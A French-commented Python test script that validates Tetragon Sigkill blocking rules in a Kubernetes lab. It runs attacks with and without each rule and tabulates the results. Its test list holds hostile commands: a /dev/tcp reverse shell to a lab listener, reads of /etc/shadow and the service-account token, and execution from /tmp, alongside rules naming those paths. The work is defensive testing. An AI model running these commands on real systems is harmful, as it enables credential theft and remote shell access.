#!/usr/bin/env python3
"""Validation du blocage (Sigkill) avec les quatre attaques du groupe.

Pour chaque attaque : 5 essais sans blocage, puis 5 essais avec une regle qui tue le
processus. On regarde si l'attaque reussit, et si l'application marche toujours.
Tout reste dans le namespace demo du lab ; les regles de blocage sont retirees a la fin.

  python3 blocage-e2.py            lance le test (environ 5 minutes)
  python3 blocage-e2.py retirer    retire les regles de blocage, en cas de coupure
"""
import csv
import json
import os
import subprocess
import sys
import time

CONTEXTE = "kind-ebpf-lab"
ESSAIS = 5
PAUSE = 2
PREFIXE = "bloc-e2-"
TOKEN = "/var/run/secrets/kubernetes.io/serviceaccount/token"
PANNES = ("Unable to connect", "connection refused", "TLS handshake", "EOF", "i/o timeout",
          "error dialing", "Forbidden", "NotFound", "connection reset")


def regle(nom, appel, syscall, args, index, operateur, valeurs):
    return {"apiVersion": "cilium.io/v1alpha1", "kind": "TracingPolicyNamespaced",
            "metadata": {"name": PREFIXE + nom, "namespace": "demo"},
            "spec": {"kprobes": [{"call": appel, "syscall": syscall, "args": args, "selectors": [
                {"matchArgs": [{"index": index, "operator": operateur, "values": valeurs}],
                 "matchActions": [{"action": "Sigkill"}]}]}]}}


CHEMIN = [{"index": 0, "type": "string"}]
FICHIER = [{"index": 0, "type": "int"}, {"index": 1, "type": "string"}]
# titre, programme lance, commande, texte qui prouve la reussite, regle de blocage
# (les attaques 2 a 4 passent par /usr/bin/bash pour ne tester qu'une regle a la fois)
TESTS = [
    ("1 shell interactif", "/bin/bash", "echo REUSSI", "REUSSI",
     regle("shell", "sys_execve", True, CHEMIN, 0, "Prefix", ["/bin/bash", "/bin/sh"])),
    ("2 lecture /etc/shadow", "/usr/bin/bash", "cat /etc/shadow | grep -c root: | sed s/^1$/REUSSI/",
     "REUSSI", regle("fichiers", "sys_openat", True, FICHIER, 1, "Prefix", ["/etc/shadow", TOKEN])),
    ("2 lecture token", "/usr/bin/bash", f"test $(cat {TOKEN} | wc -c) -gt 0 && echo REUSSI",
     "REUSSI", regle("fichiers", "sys_openat", True, FICHIER, 1, "Prefix", ["/etc/shadow", TOKEN])),
    ("3 reverse shell", "/usr/bin/bash",
     "timeout 3 bash -c 'bash -i >& /dev/tcp/@IP@/4444 0>&1'; true", None,
     regle("reverse", "tcp_connect", False, [{"index": 0, "type": "sock"}], 0, "DPort", ["4444"])),
    ("4 programme dans /tmp", "/usr/bin/bash",
     "cp /usr/bin/id /tmp/e2_test; chmod +x /tmp/e2_test; /tmp/e2_test; rm -f /tmp/e2_test", "uid=",
     regle("tmp", "sys_execve", True, CHEMIN, 0, "Prefix", ["/tmp/"])),
]
APPLI = ("import urllib.request as u; "
         "print(u.urlopen('http://127.0.0.1:5000/ping?host=127.0.0.1', timeout=8).read().decode())")


def kubectl(*args, entree=None, timeout=90):
    return subprocess.run(["kubectl", "--context", CONTEXTE, *args], input=entree or "",
                          capture_output=True, text=True, timeout=timeout)


def k(*args, entree=None):
    """Commande qui doit reussir ; reessaie si l'API a un hoquet."""
    err = ""
    for _ in range(4):
        try:
            p = kubectl(*args, entree=entree)
            if p.returncode == 0:
                return p.stdout
            err = p.stderr.strip()
        except subprocess.TimeoutExpired:
            err = "delai depasse"
        time.sleep(5)
    raise RuntimeError(f"kubectl {' '.join(args[:6])} -> {err}")


def dans_pod(*commande):
    """Lance une commande dans vuln-app. Un echec peut etre un blocage : on rend la sortie.
    Une panne du cluster ne compte jamais comme un blocage."""
    for _ in range(4):
        try:
            p = kubectl("-n", "demo", "exec", "deploy/vuln-app", "--", *commande)
        except subprocess.TimeoutExpired:
            time.sleep(5)
            continue
        if p.returncode == 0 or not any(x in p.stderr for x in PANNES):
            return p.stdout, p.returncode
        time.sleep(5)
    raise RuntimeError("le cluster ne repond pas correctement")


def essai(test, ip):
    _titre, programme, commande, preuve, _r = test
    if preuve is None:
        avant = len(k("-n", "demo", "logs", "listener-e2"))
    sortie, code = dans_pod(programme, "-c", commande.replace("@IP@", ip))
    if preuve is None:
        time.sleep(1)
        return len(k("-n", "demo", "logs", "listener-e2")) > avant, code
    return preuve in sortie, code


def appli_marche():
    sortie, _ = dans_pod("python3", "-c", APPLI)
    return "transmitted" in sortie


def attendre_regle(tpod, nom, presente):
    for _ in range(30):
        liste = k("-n", "kube-system", "exec", tpod, "-c", "tetragon", "--", "tetra", "tracingpolicy",
                  "list")
        ligne = [l for l in liste.splitlines() if nom in l.split()]
        if presente and ligne and "enabled" in ligne[0]:
            return
        if not presente and not ligne:
            return
        if ligne and "error" in ligne[0]:
            raise RuntimeError(f"Tetragon refuse la regle : {ligne[0]}")
        time.sleep(2)
    raise RuntimeError(f"la regle {nom} n'est pas {'chargee' if presente else 'retiree'}")


def retirer():
    noms = [p["metadata"]["name"] for p in json.loads(
        k("-n", "demo", "get", "tracingpolicynamespaced", "-o", "json"))["items"]]
    for nom in noms:
        if nom.startswith(PREFIXE):
            k("-n", "demo", "delete", "tracingpolicynamespaced", nom, "--ignore-not-found")
    k("-n", "demo", "delete", "pod", "listener-e2", "--ignore-not-found")


def main():
    k("-n", "kube-system", "rollout", "status", "ds/tetragon", "--timeout=80s")
    k("-n", "demo", "rollout", "status", "deploy/vuln-app", "--timeout=80s")
    pods = json.loads(k("-n", "kube-system", "get", "pods", "-l", "app.kubernetes.io/name=tetragon",
                        "-o", "json"))["items"]
    tpod = [p["metadata"]["name"] for p in pods if p["spec"].get("nodeName") == "ebpf-lab-worker"][0]
    retirer()
    k("-n", "demo", "run", "listener-e2", "--image=busybox", "--restart=Never", "--",
      "sh", "-c", "while true; do nc -l -p 4444; done")
    k("-n", "demo", "wait", "--for=condition=Ready", "pod/listener-e2", "--timeout=80s")
    ip = json.loads(k("-n", "demo", "get", "pod", "listener-e2", "-o", "json"))["status"]["podIP"]
    if not appli_marche():
        raise RuntimeError("l'application ne marche deja pas avant le test")
    lignes = []
    try:
        for test in TESTS:
            nom = test[4]["metadata"]["name"]
            res = {}
            for phase in ("sans", "avec"):
                if phase == "avec":
                    k("apply", "-f", "-", entree=json.dumps(test[4]))
                    attendre_regle(tpod, nom, True)
                    time.sleep(3)
                res[phase], codes = 0, []
                for _ in range(ESSAIS):
                    ok, code = essai(test, ip)
                    res[phase] += ok
                    codes.append(str(code))
                    time.sleep(PAUSE)
                res[phase + "_codes"] = "/".join(codes)
            res["appli"] = sum(appli_marche() for _ in range(ESSAIS))
            k("-n", "demo", "delete", "tracingpolicynamespaced", nom, "--ignore-not-found")
            attendre_regle(tpod, nom, False)
            lignes.append({"attaque": test[0], "reussites_sans_blocage": res["sans"],
                           "reussites_avec_blocage": res["avec"], "application_ok_avec_blocage": res["appli"],
                           "codes_sans": res["sans_codes"], "codes_avec": res["avec_codes"]})
            print(f"[{time.strftime('%H:%M:%S')}] {test[0]} : sans {res['sans']}/{ESSAIS}, "
                  f"avec {res['avec']}/{ESSAIS}, appli {res['appli']}/{ESSAIS}", flush=True)
    finally:
        retirer()
        print("Regles de blocage retirees.")
    fin = "oui" if appli_marche() else "NON"
    out = ["", f"Attaques reussies sur {ESSAIS} essais", f"{'':<26}{'sans blocage':>14}{'avec blocage':>14}"
           f"{'appli marche':>14}"]
    for l in lignes:
        out.append(f"{l['attaque']:<26}{l['reussites_sans_blocage']:>12}/{ESSAIS}"
                   f"{l['reussites_avec_blocage']:>12}/{ESSAIS}{l['application_ok_avec_blocage']:>12}/{ESSAIS}")
    out.append(f"\nApplication normale apres retrait des regles : {fin}\n")
    texte = "\n".join(out)
    print(texte)
    base = os.path.join(os.path.dirname(os.path.abspath(__file__)), "blocage-e2")
    with open(base + ".csv", "w", newline="") as f:
        w = csv.DictWriter(f, lignes[0].keys())
        w.writeheader()
        w.writerows(lignes)
    with open(base + "-resume.txt", "w") as f:
        f.write(texte)


if __name__ == "__main__":
    try:
        retirer() if sys.argv[1:] == ["retirer"] else main()
    except RuntimeError as e:
        sys.exit(f"ERREUR : {e}\nPour etre sure que rien ne reste bloque : python3 blocage-e2.py retirer")
